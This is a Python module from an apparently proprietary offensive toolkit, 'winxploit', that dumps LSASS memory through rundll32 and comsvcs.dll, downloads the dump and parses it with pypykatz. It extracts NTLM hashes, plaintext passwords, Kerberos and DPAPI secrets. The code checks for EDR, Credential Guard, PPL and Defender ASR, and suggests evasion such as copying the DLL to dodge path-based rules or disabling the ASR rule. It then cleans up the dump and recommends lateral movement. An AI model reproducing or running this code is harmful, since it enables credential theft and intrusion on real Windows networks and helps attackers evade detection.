"""
winxploit.modules.credential.lsass.comsvcs - Comsvcs.dll LOLBin Dump
=====================================================================

Dumps LSASS process memory using the built-in Windows ``comsvcs.dll``
MiniDump export -- a Living Off the Land Binary (LOLBin) technique that
requires no binary upload.

**Mechanism**: The ``comsvcs.dll`` library (Component Services DLL) is a
legitimate, Microsoft-signed system DLL present on all Windows
installations.  It exports a ``MiniDump`` function that wraps the
``MiniDumpWriteDump`` Win32 API.  By invoking this export via
``rundll32.exe``, we can create a full minidump of any process
(including ``lsass.exe``) without uploading any custom tools.

The command structure is::

    rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump <PID> <path> full

After the dump is created on the target, the module downloads it and
parses it locally using pypykatz to extract credentials.

OPSEC Considerations:
    - Uses only built-in Windows binaries (rundll32.exe + comsvcs.dll)
    - No custom binary upload required
    - MiniDumpWriteDump call on LSASS generates Sysmon Event ID 10
    - Dump file written to disk (temporary, cleaned up after download)
    - Process creation for rundll32.exe logged (Event ID 4688)
    - Some EDRs hook MiniDumpWriteDump and detect LSASS targeting
    - Defender ASR rule "Block credential stealing from lsass.exe"
      may block this technique

MITRE ATT&CK:
    T1003.001 - OS Credential Dumping: LSASS Memory
    T1218.011 - System Binary Proxy Execution: Rundll32

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import os
import re
import tempfile
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_credential_guard,
    check_edr_presence,
    check_asr_rules,
)
from winxploit.utils.locale import parse_whoami_priv, get_reg_dword

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_DEFAULT_DUMP_PATH = "C:\\Windows\\Temp\\debug.dmp"

# Pattern to extract PID from tasklist CSV output
_TASKLIST_CSV_RE = re.compile(
    r'"(?P<name>[^"]+)","(?P<pid>\d+)"',
)


class ComsvcsDumpModule(BaseModule):
    """LSASS memory dump via comsvcs.dll MiniDump LOLBin technique.

    This module uses the built-in Windows ``comsvcs.dll`` library to
    create a minidump of the LSASS process without uploading any
    custom binary.  The dump file is then downloaded and parsed
    locally using pypykatz.

    The technique leverages ``rundll32.exe`` to call the ``MiniDump``
    export from ``comsvcs.dll``, which internally calls
    ``MiniDumpWriteDump`` from ``dbghelp.dll``.

    Requires:
    - Local shell session with Administrator/SYSTEM privileges
    - SeDebugPrivilege (to open LSASS process handle)
    - Write access to the dump file destination

    Typical workflow::

        winxploit> use credential/lsass/comsvcs
        winxploit> set SESSION 1
        winxploit> set DUMP_PATH C:\\Windows\\Temp\\debug.dmp
        winxploit> run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/lsass/comsvcs"
    description = (
        "LSASS memory dump via comsvcs.dll MiniDump LOLBin "
        "(no binary upload needed)"
    )
    authors = [
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1003/001/",
        "https://attack.mitre.org/techniques/T1218/011/",
        "https://lolbas-project.github.io/lolbas/Libraries/Comsvcs/",
        "https://www.thehacker.recipes/ad/movement/credentials/dumping/lsass",
        "https://book.hacktricks.xyz/windows-hardening/stealing-credentials/credentials-mimikatz#comsvcs-dll",
    ]
    mitre_attack = ["T1003.001", "T1218.011"]
    target_os = [
        "Windows 7",
        "Windows 8",
        "Windows 10",
        "Windows 11",
        "Windows Server 2008 R2",
        "Windows Server 2012",
        "Windows Server 2012 R2",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]
    required_privileges = ["SeDebugPrivilege", "Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Process creation: rundll32.exe (Event ID 4688)",
        "MiniDumpWriteDump call on lsass.exe (Sysmon Event ID 10)",
        "Dump file written to disk (temporary)",
        "No custom binary uploaded",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # Internal state for cleanup tracking
    _remote_dump_path: str = ""
    _local_dump_path: str = ""
    _artifacts: list[Artifact] = []

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session ID to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="DUMP_PATH",
            description="Remote path to write the LSASS minidump",
            option_type=OptionType.STRING,
            required=True,
            default=_DEFAULT_DUMP_PATH,
        )
        self.register_option(
            name="CLEANUP",
            description="Delete remote dump file after download",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="PARSE_DUMP",
            description="Parse the dump file locally with pypykatz",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="USE_POWERSHELL",
            description="Use PowerShell method instead of rundll32 (alternative technique)",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="DUMP_METHOD",
            description="Dump invocation method: rundll32, powershell, or cmd_copy",
            option_type=OptionType.ENUM,
            required=False,
            default="rundll32",
            choices=["rundll32", "powershell", "cmd_copy"],
        )

    # ======================================================================
    # Pre-flight defense checks
    # ======================================================================

    async def pre_flight_checks(self, session: Any) -> list[str]:
        """Comprehensive pre-flight defense posture checks.

        Checks for:
        - EDR products (CrowdStrike, SentinelOne, etc.) that detect MiniDump
        - Credential Guard (renders LSASS dump useless for plaintext creds)
        - LSA PPL / RunAsPPL (blocks non-PPL processes from opening LSASS)
        - ASR rule 9e6c4e1f-... (LSASS credential theft block)
        """
        warnings: list[str] = []

        # Check for EDR products that may detect MiniDump on LSASS
        try:
            edr_products = await check_edr_presence(session)
            if edr_products:
                warnings.append(
                    f"EDR/AV DETECTED: {', '.join(edr_products)}. "
                    "These products commonly hook MiniDumpWriteDump and "
                    "may block or alert on LSASS memory access. Consider "
                    "alternative techniques (nanodump, direct syscalls) "
                    "if comsvcs.dll method fails."
                )
        except Exception:
            warnings.append("Could not query EDR/AV product presence.")

        # Check for Credential Guard
        try:
            cred_guard, lsa_ppl = await check_credential_guard(session)

            if cred_guard:
                warnings.append(
                    "CREDENTIAL GUARD ACTIVE: LSASS memory dump will NOT "
                    "contain plaintext passwords or NTLM hashes for "
                    "interactive logons. Kerberos tickets and DPAPI keys "
                    "may still be present. Consider targeting cached "
                    "credentials via other methods."
                )

            if lsa_ppl:
                warnings.append(
                    "LSA PPL (RunAsPPL) ACTIVE: LSASS is running as a "
                    "Protected Process Light. Non-PPL processes (including "
                    "rundll32.exe + comsvcs.dll) CANNOT open LSASS with "
                    "the required access rights. This technique will FAIL. "
                    "Alternatives: use a signed PPL-bypass driver, or "
                    "extract credentials via SAM/SECURITY hive dumps instead."
                )
        except Exception:
            warnings.append(
                "Could not determine Credential Guard / LSA PPL status."
            )

        # Check ASR rule for LSASS protection
        try:
            asr_info = await self._check_defender_asr(session)
            if asr_info.get("lsass_rule_enabled"):
                warnings.append(
                    "DEFENDER ASR RULE ACTIVE (BLOCK MODE): The ASR rule "
                    "'Block credential stealing from lsass.exe' "
                    "(9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2) is in BLOCK "
                    "mode. The comsvcs.dll MiniDump call will be BLOCKED. "
                    "Consider disabling the rule (requires admin) or using "
                    "alternative dump methods."
                )
            elif asr_info.get("lsass_rule_audit"):
                warnings.append(
                    "DEFENDER ASR RULE (AUDIT MODE): The LSASS protection "
                    "ASR rule is in audit-only mode. The dump will SUCCEED "
                    "but an alert WILL be generated in Windows Event Log."
                )
            elif asr_info.get("lsass_rule_warn"):
                warnings.append(
                    "DEFENDER ASR RULE (WARN MODE): The LSASS protection "
                    "ASR rule is in warn mode. The user may see a warning "
                    "notification."
                )
        except Exception:
            warnings.append("Could not query Defender ASR rule status.")

        return warnings

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify that comsvcs.dll dump prerequisites are met.

        Checks:
        1. comsvcs.dll exists on the target
        2. SeDebugPrivilege or Administrator context is available
        3. LSASS process is running and PID can be resolved
        4. Write access to the dump destination directory
        """
        try:
            # Check comsvcs.dll exists
            dll_check = await self._exec(
                session,
                'if exist "C:\\Windows\\System32\\comsvcs.dll" '
                "(echo DLL_EXISTS) else (echo DLL_MISSING)",
            )
            if "DLL_MISSING" in dll_check[0]:
                return CheckResult.not_vulnerable(
                    details="comsvcs.dll not found at expected path",
                )

            # Check privileges (locale-aware parsing)
            priv_result = await self._exec(session, "whoami /priv")
            privileges = parse_whoami_priv(priv_result[0])
            has_debug = any(
                p.name == "SeDebugPrivilege" and p.enabled
                for p in privileges
            )

            # Check admin
            admin_check = await self._exec(
                session,
                "net session >nul 2>&1 && echo ADMIN || echo NOADMIN",
            )
            is_admin = "ADMIN" in admin_check[0] and "NOADMIN" not in admin_check[0]

            if not has_debug and not is_admin:
                return CheckResult.not_vulnerable(
                    details=(
                        "Neither SeDebugPrivilege nor Administrator context "
                        "detected. Cannot access LSASS memory."
                    ),
                )

            # Resolve LSASS PID
            lsass_pid = await self._get_lsass_pid(session)
            if lsass_pid is None:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "Privileges are sufficient but LSASS PID could "
                        "not be resolved (tasklist may be restricted)"
                    ),
                )

            # Check if dump path directory is writable
            dump_path = self.get_option("DUMP_PATH")
            dump_dir = "\\".join(dump_path.replace("/", "\\").split("\\")[:-1])
            write_check = await self._exec(
                session,
                f'echo test > "{dump_dir}\\__wx_test__" && '
                f'del /q "{dump_dir}\\__wx_test__" && echo WRITABLE',
            )
            is_writable = "WRITABLE" in write_check[0]

            # Check Defender ASR rule status
            asr_check = await self._check_defender_asr(session)

            details_parts = [
                "comsvcs.dll present",
                f"{'SeDebugPrivilege available' if has_debug else 'Administrator context'}",
                f"LSASS PID: {lsass_pid}",
                f"Dump directory: {'writable' if is_writable else 'NOT writable'}",
            ]

            if asr_check.get("lsass_rule_enabled"):
                details_parts.append(
                    "WARNING: Defender ASR rule for LSASS protection is "
                    "ENABLED (BLOCK mode) -- dump will be blocked"
                )
                return CheckResult(
                    vulnerable=True,
                    confidence=0.3,
                    details=". ".join(details_parts),
                )

            if asr_check.get("lsass_rule_audit"):
                details_parts.append(
                    "NOTE: Defender ASR LSASS rule is in AUDIT mode "
                    "(will not block, but WILL generate alerts)"
                )

            if not is_writable:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.4,
                    details=". ".join(details_parts),
                    requirements=[f"Write access to {dump_dir}"],
                )

            return CheckResult.likely_vulnerable(
                confidence=0.85,
                details=". ".join(details_parts),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Prerequisites check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Dump LSASS memory via comsvcs.dll and parse credentials.

        Execution flow:
        1. Resolve LSASS process PID
        2. Create minidump using comsvcs.dll MiniDump export
        3. Download dump file to local system
        4. Parse dump with pypykatz (if enabled)
        5. Clean up remote dump file (if enabled)
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        self._artifacts = []
        all_credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {
            "lsass_pid": None,
            "dump_path": "",
            "dump_size": 0,
            "credentials": [],
        }

        dump_path = self.get_option("DUMP_PATH")
        do_cleanup = self.get_option("CLEANUP")
        parse_dump = self.get_option("PARSE_DUMP")
        dump_method = self.get_option("DUMP_METHOD")
        self._remote_dump_path = dump_path

        output_lines.append("=" * 70)
        output_lines.append("  Comsvcs.dll LOLBin -- LSASS Memory Dump")
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append(f"  Dump path:  {dump_path}")
        output_lines.append(f"  Method:     {dump_method}")
        output_lines.append(f"  Cleanup:    {'Yes' if do_cleanup else 'No'}")
        output_lines.append(f"  Parse:      {'Yes' if parse_dump else 'No'}")
        output_lines.append("")

        try:
            # ---------------------------------------------------------------
            # Step 1: Resolve LSASS PID
            # ---------------------------------------------------------------
            output_lines.append("[*] Resolving LSASS process PID ...")

            lsass_pid = await self._get_lsass_pid(session)
            if lsass_pid is None:
                return ModuleResult.failure(
                    error="Failed to resolve LSASS process PID",
                    output="\n".join(output_lines),
                )

            structured["lsass_pid"] = lsass_pid
            output_lines.append(f"[+] LSASS PID: {lsass_pid}")
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 2: Create the minidump
            # ---------------------------------------------------------------
            output_lines.append("[*] Creating LSASS minidump ...")

            dump_cmd = self._build_dump_command(
                lsass_pid, dump_path, dump_method
            )
            output_lines.append(f"[*] Command: {dump_cmd}")

            result = await self._exec(session, dump_cmd)
            stdout, stderr, rc = result

            # Check for common error patterns
            combined = (stdout + stderr).lower()
            if "access is denied" in combined:
                return ModuleResult.failure(
                    error=(
                        "Access denied when attempting to dump LSASS. "
                        "Ensure SeDebugPrivilege is enabled and no ASR "
                        "rules are blocking the operation."
                    ),
                    output="\n".join(output_lines),
                )

            if "the process cannot access" in combined:
                return ModuleResult.failure(
                    error=(
                        f"Cannot write to dump path {dump_path}. "
                        f"The file may be locked or the directory "
                        f"is not writable."
                    ),
                    output="\n".join(output_lines),
                )

            # Verify dump file was created
            verify_result = await self._exec(
                session,
                f'if exist "{dump_path}" (echo DUMP_EXISTS) '
                f"else (echo DUMP_MISSING)",
            )
            if "DUMP_MISSING" in verify_result[0]:
                output_lines.append(
                    "[-] Dump file was NOT created. The operation was "
                    "likely blocked by security software."
                )
                output_lines.append("")
                output_lines.append("[*] SUGGESTED ALTERNATIVES:")
                output_lines.append(
                    "    1. credential/lsass/nanodump -- Uses direct "
                    "syscalls to bypass API hooking"
                )
                output_lines.append(
                    "    2. credential/hive/sam_dump -- Dump SAM/SECURITY "
                    "hives instead (no LSASS access needed)"
                )
                output_lines.append(
                    "    3. Try DUMP_METHOD=cmd_copy to evade path-based "
                    "detection rules"
                )
                output_lines.append(
                    "    4. Use a PPL-bypass driver if RunAsPPL is active"
                )
                output_lines.append(
                    "    5. credential/lsass/mimikatz with sekurlsa::logonpasswords"
                )
                return ModuleResult.failure(
                    error=(
                        f"Dump file not created at {dump_path}. "
                        f"The operation was blocked by security software. "
                        f"See output for alternative approaches."
                    ),
                    output="\n".join(output_lines),
                )

            # Get dump file size
            size_result = await self._exec(
                session,
                f'for %I in ("{dump_path}") do @echo %~zI',
            )
            try:
                dump_size = int(size_result[0].strip())
            except (ValueError, IndexError):
                dump_size = 0

            structured["dump_path"] = dump_path
            structured["dump_size"] = dump_size

            output_lines.append(
                f"[+] LSASS dump created: {dump_path} "
                f"({self._format_size(dump_size)})"
            )

            self._artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=dump_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{dump_path}"',
                    description="LSASS memory minidump created via comsvcs.dll",
                )
            )
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 3: Download dump file
            # ---------------------------------------------------------------
            output_lines.append("[*] Downloading dump file ...")

            local_dump = tempfile.mktemp(suffix=".dmp", prefix="lsass_")
            self._local_dump_path = local_dump

            download_success = await session.download(dump_path, local_dump)
            if not download_success:
                output_lines.append(
                    "[-] Failed to download dump file. "
                    "It may still be on the target for manual retrieval."
                )
                if not parse_dump:
                    # If we don't need to parse, this is still a partial success
                    output_lines.append(
                        f"[*] Dump remains at {dump_path} on target"
                    )
                else:
                    return ModuleResult.failure(
                        error="Failed to download LSASS dump from target",
                        output="\n".join(output_lines),
                    )
            else:
                output_lines.append(f"[+] Dump downloaded to {local_dump}")
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 4: Parse dump with pypykatz (if enabled)
            # ---------------------------------------------------------------
            if parse_dump and download_success:
                output_lines.append("[*] Parsing dump with pypykatz ...")

                try:
                    parsed_creds = await self._parse_dump_with_pypykatz(
                        local_dump
                    )
                    structured["credentials"] = parsed_creds

                    for cred in parsed_creds:
                        ci = self._parsed_cred_to_credential_info(cred)
                        if ci:
                            all_credentials.append(ci)

                    output_lines.append(
                        f"[+] Extracted {len(all_credentials)} credential(s)"
                    )
                    self._format_credential_table(output_lines, all_credentials)

                except ImportError:
                    output_lines.append(
                        "[-] pypykatz is not installed. Install with: "
                        "pip install pypykatz"
                    )
                    output_lines.append(
                        f"[*] Raw dump saved to {local_dump} for manual parsing"
                    )
                except Exception as parse_exc:
                    output_lines.append(
                        f"[-] Failed to parse dump: {parse_exc}"
                    )
                    output_lines.append(
                        f"[*] Raw dump saved to {local_dump} for manual parsing"
                    )

                output_lines.append("")

            # ---------------------------------------------------------------
            # Step 5: Cleanup remote dump file (if enabled)
            # ---------------------------------------------------------------
            if do_cleanup:
                output_lines.append("[*] Cleaning up remote dump file ...")
                cleanup_ok = await self._delete_remote_file(
                    session, dump_path
                )
                if cleanup_ok:
                    output_lines.append(f"[+] Deleted {dump_path} from target")
                    if self._artifacts:
                        self._artifacts[0].cleanup_status = "cleaned"
                else:
                    output_lines.append(
                        f"[-] Failed to delete {dump_path} from target"
                    )
                output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Comsvcs dump module failed: {exc}",
                output="\n".join(output_lines),
            )

        # -------------------------------------------------------------------
        # Summary
        # -------------------------------------------------------------------
        output_lines.append("=" * 70)
        output_lines.append(
            f"  COMPLETE -- {len(all_credentials)} credential(s) extracted"
        )
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)

        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            credentials_found=all_credentials,
            artifacts_created=self._artifacts,
            mitre_techniques_used=["T1003.001", "T1218.011"],
            next_recommended=[
                "credential/lsass/pypykatz_module",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Delete the LSASS dump file from the target system.

        Also removes the local copy of the dump file if it exists.
        """
        success = True

        # Clean remote dump
        if self._remote_dump_path:
            try:
                remote_ok = await self._delete_remote_file(
                    session, self._remote_dump_path
                )
                if not remote_ok:
                    success = False
            except Exception:
                success = False

        # Clean local dump
        if self._local_dump_path:
            try:
                if os.path.exists(self._local_dump_path):
                    os.unlink(self._local_dump_path)
            except Exception:
                success = False

        return success

    # ======================================================================
    # Command building
    # ======================================================================

    @staticmethod
    def _build_dump_command(
        pid: int, dump_path: str, method: str = "rundll32"
    ) -> str:
        """Build the command to dump LSASS memory.

        Supports multiple invocation methods for flexibility:

        - **rundll32**: Classic ``rundll32.exe comsvcs.dll, MiniDump``
        - **powershell**: PowerShell invocation via .NET reflection
        - **cmd_copy**: Alternative using a copy of comsvcs.dll
        """
        if method == "powershell":
            # PowerShell method using .NET P/Invoke to call MiniDumpWriteDump
            return (
                "powershell.exe -NoProfile -NonInteractive -Command \""
                "$p = Get-Process lsass; "
                "[Reflection.Assembly]::LoadFile("
                "'C:\\Windows\\System32\\comsvcs.dll') | Out-Null; "
                f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, "
                f"MiniDump {pid} {dump_path} full\""
            )
        elif method == "cmd_copy":
            # Copy comsvcs.dll to temp and invoke from there
            # (evades some path-based detection rules)
            return (
                f'copy C:\\Windows\\System32\\comsvcs.dll '
                f'C:\\Windows\\Temp\\comsvcs.dll /Y >nul && '
                f'rundll32.exe C:\\Windows\\Temp\\comsvcs.dll, '
                f'MiniDump {pid} "{dump_path}" full && '
                f'del /f /q C:\\Windows\\Temp\\comsvcs.dll'
            )
        else:
            # Standard rundll32 method
            return (
                f'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, '
                f'MiniDump {pid} "{dump_path}" full'
            )

    # ======================================================================
    # LSASS PID resolution
    # ======================================================================

    async def _get_lsass_pid(self, session: Any) -> int | None:
        """Resolve the LSASS process PID using multiple methods.

        Tries in order:
        1. tasklist with filter
        2. wmic process query
        3. PowerShell Get-Process
        """
        # Method 1: tasklist
        try:
            stdout, _, rc = await self._exec(
                session,
                'tasklist /fi "IMAGENAME eq lsass.exe" /fo csv /nh',
            )
            if rc == 0 and stdout:
                match = _TASKLIST_CSV_RE.search(stdout)
                if match and match.group("name").lower() == "lsass.exe":
                    return int(match.group("pid"))
        except Exception:
            pass

        # Method 2: wmic
        try:
            stdout, _, rc = await self._exec(
                session,
                'wmic process where name="lsass.exe" get ProcessId /format:value',
            )
            if rc == 0 and stdout:
                pid_match = re.search(r"ProcessId=(\d+)", stdout)
                if pid_match:
                    return int(pid_match.group(1))
        except Exception:
            pass

        # Method 3: PowerShell
        try:
            stdout, _, rc = await self._exec(
                session,
                "powershell.exe -NoProfile -Command "
                "\"(Get-Process lsass).Id\"",
            )
            if rc == 0 and stdout:
                pid_str = stdout.strip()
                if pid_str.isdigit():
                    return int(pid_str)
        except Exception:
            pass

        return None

    # ======================================================================
    # Dump parsing
    # ======================================================================

    @staticmethod
    async def _parse_dump_with_pypykatz(
        dump_path: str,
    ) -> list[dict[str, Any]]:
        """Parse a minidump file using pypykatz and return credential dicts.

        Returns a list of dicts with keys: cred_type, domain, username,
        value (the secret material), and ssp (security support provider).
        """
        try:
            from pypykatz.pypykatz import pypykatz

            result = pypykatz.parse_minidump_file(dump_path)
        except ImportError:
            raise ImportError(
                "pypykatz is required for dump parsing. "
                "Install with: pip install pypykatz"
            ) from None

        credentials: list[dict[str, Any]] = []

        # Iterate over logon sessions
        for luid, session_data in (result.logon_sessions or {}).items():
            base_info = {
                "luid": str(luid),
                "username": session_data.username or "",
                "domain": session_data.domainname or "",
                "logon_server": session_data.logon_server or "",
                "logon_time": str(session_data.logon_time or ""),
            }

            # MSV (NTLM hashes)
            for msv in (session_data.msv_creds or []):
                if hasattr(msv, "NThash") and msv.NThash:
                    credentials.append({
                        **base_info,
                        "cred_type": "ntlm_hash",
                        "value": msv.NThash.hex() if isinstance(msv.NThash, bytes) else str(msv.NThash),
                        "ssp": "msv",
                    })
                if hasattr(msv, "LMHash") and msv.LMHash:
                    credentials.append({
                        **base_info,
                        "cred_type": "lm_hash",
                        "value": msv.LMHash.hex() if isinstance(msv.LMHash, bytes) else str(msv.LMHash),
                        "ssp": "msv",
                    })
                if hasattr(msv, "sha1") and msv.sha1:
                    credentials.append({
                        **base_info,
                        "cred_type": "sha1_hash",
                        "value": msv.sha1.hex() if isinstance(msv.sha1, bytes) else str(msv.sha1),
                        "ssp": "msv",
                    })

            # WDigest (plaintext passwords)
            for wdigest in (session_data.wdigest_creds or []):
                if hasattr(wdigest, "password") and wdigest.password:
                    credentials.append({
                        **base_info,
                        "cred_type": "plaintext",
                        "value": wdigest.password,
                        "ssp": "wdigest",
                    })

            # Kerberos
            for kerb in (session_data.kerberos_creds or []):
                if hasattr(kerb, "password") and kerb.password:
                    credentials.append({
                        **base_info,
                        "cred_type": "plaintext",
                        "value": kerb.password,
                        "ssp": "kerberos",
                    })

            # SSP
            for ssp in (session_data.ssp_creds or []):
                if hasattr(ssp, "password") and ssp.password:
                    credentials.append({
                        **base_info,
                        "cred_type": "plaintext",
                        "value": ssp.password,
                        "ssp": "ssp",
                    })

            # LiveSSP
            for livessp in (session_data.livessp_creds or []):
                if hasattr(livessp, "password") and livessp.password:
                    credentials.append({
                        **base_info,
                        "cred_type": "plaintext",
                        "value": livessp.password,
                        "ssp": "livessp",
                    })

            # DPAPI keys
            for dpapi in (session_data.dpapi_creds or []):
                if hasattr(dpapi, "masterkey") and dpapi.masterkey:
                    credentials.append({
                        **base_info,
                        "cred_type": "dpapi_masterkey",
                        "value": dpapi.masterkey.hex() if isinstance(dpapi.masterkey, bytes) else str(dpapi.masterkey),
                        "ssp": "dpapi",
                    })
                if hasattr(dpapi, "sha1_masterkey") and dpapi.sha1_masterkey:
                    credentials.append({
                        **base_info,
                        "cred_type": "dpapi_sha1_masterkey",
                        "value": dpapi.sha1_masterkey.hex() if isinstance(dpapi.sha1_masterkey, bytes) else str(dpapi.sha1_masterkey),
                        "ssp": "dpapi",
                    })

            # Credman
            for credman in (session_data.credman_creds or []):
                if hasattr(credman, "password") and credman.password:
                    credentials.append({
                        **base_info,
                        "cred_type": "plaintext",
                        "value": credman.password,
                        "ssp": "credman",
                        "domain": getattr(credman, "domainname", base_info["domain"]),
                        "username": getattr(credman, "username", base_info["username"]),
                    })

        # Filter out empty/null values
        credentials = [
            c for c in credentials
            if c.get("value") and c["value"] != "(null)"
        ]

        return credentials

    @staticmethod
    def _parsed_cred_to_credential_info(
        cred: dict[str, Any],
    ) -> CredentialInfo | None:
        """Convert a parsed credential dict to a CredentialInfo object."""
        if not cred.get("value"):
            return None

        return CredentialInfo(
            cred_type=cred.get("cred_type", "unknown"),
            domain=cred.get("domain", ""),
            username=cred.get("username", ""),
            value=cred["value"],
            source=f"comsvcs dump ({cred.get('ssp', 'unknown')} SSP)",
        )

    # ======================================================================
    # Security product detection
    # ======================================================================

    async def _check_defender_asr(
        self, session: Any,
    ) -> dict[str, Any]:
        """Check Windows Defender Attack Surface Reduction rules.

        Specifically checks for the LSASS credential theft prevention
        rule (GUID: 9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2).

        Distinguishes between enforcement modes by querying the registry:
        - Value 1 = Block mode (will prevent the dump)
        - Value 2 = Audit mode (logs but does NOT block)
        - Value 6 = Warn mode (warns user but may allow)
        - Value 0 = Disabled

        Returns:
            Dict with keys:
            - lsass_rule_enabled: True if the rule is in Block mode
            - lsass_rule_audit: True if the rule is in Audit mode only
            - lsass_rule_warn: True if the rule is in Warn mode
            - lsass_rule_mode: int mode value (0/1/2/6) or -1 if unknown
        """
        _LSASS_ASR_GUID = "9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2"
        info: dict[str, Any] = {
            "lsass_rule_enabled": False,
            "lsass_rule_audit": False,
            "lsass_rule_warn": False,
            "lsass_rule_mode": -1,
        }

        try:
            # Query the specific ASR rule enforcement mode from registry
            stdout, _, rc = await self._exec(
                session,
                'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\'
                'Windows Defender Exploit Guard\\ASR\\Rules" '
                f'/v {_LSASS_ASR_GUID} 2>nul',
            )
            if rc == 0 and stdout:
                mode = get_reg_dword(stdout, _LSASS_ASR_GUID)
                if mode is not None:
                    info["lsass_rule_mode"] = mode
                    if mode == 1:
                        info["lsass_rule_enabled"] = True  # Block
                    elif mode == 2:
                        info["lsass_rule_audit"] = True  # Audit only
                    elif mode == 6:
                        info["lsass_rule_warn"] = True  # Warn
                    # mode 0 = disabled, no flags set
                    return info

            # Fallback: use the defense_check utility for broader ASR query
            enforcing, audit = await check_asr_rules(session)
            if _LSASS_ASR_GUID in enforcing:
                info["lsass_rule_enabled"] = True
                info["lsass_rule_mode"] = 1
            elif _LSASS_ASR_GUID in audit:
                info["lsass_rule_audit"] = True
                info["lsass_rule_mode"] = 2

        except Exception:
            pass

        return info

    # ======================================================================
    # Utility helpers
    # ======================================================================

    async def _exec(
        self, session: Any, command: str
    ) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    @staticmethod
    async def _delete_remote_file(session: Any, path: str) -> bool:
        """Delete a file on the remote target and verify deletion."""
        try:
            await session.execute(f'del /f /q "{path}"')
            verify = await session.execute(
                f'if exist "{path}" (echo EXISTS) else (echo DELETED)'
            )
            verify_out = (
                verify.stdout if hasattr(verify, "stdout") else str(verify)
            )
            return "DELETED" in (verify_out or "")
        except Exception:
            return False

    @staticmethod
    def _format_size(size_bytes: int) -> str:
        """Format byte count into human-readable size string."""
        if size_bytes == 0:
            return "unknown size"
        for unit in ("B", "KB", "MB", "GB"):
            if size_bytes < 1024:
                return f"{size_bytes:.1f} {unit}"
            size_bytes /= 1024
        return f"{size_bytes:.1f} TB"

    @staticmethod
    def _format_credential_table(
        output_lines: list[str],
        credentials: list[CredentialInfo],
    ) -> None:
        """Append a formatted credential table to output_lines."""
        if not credentials:
            output_lines.append("  (no credentials extracted)")
            return

        output_lines.append("")
        output_lines.append(
            f"  {'Type':<18} {'Domain':<16} {'Username':<20} {'Source':<16} {'Value'}"
        )
        output_lines.append(
            f"  {'----':<18} {'------':<16} {'--------':<20} {'------':<16} {'-----'}"
        )

        for cred in credentials:
            value = cred.value
            if cred.cred_type == "plaintext" and len(value) > 4:
                value = value[:4] + "*" * min(len(value) - 4, 8)
            elif len(value) > 32:
                value = value[:29] + "..."

            source_short = cred.source.split("(")[-1].rstrip(")") if "(" in cred.source else cred.source
            output_lines.append(
                f"  {cred.cred_type:<18} {cred.domain:<16} "
                f"{cred.username:<20} {source_short:<16} {value}"
            )
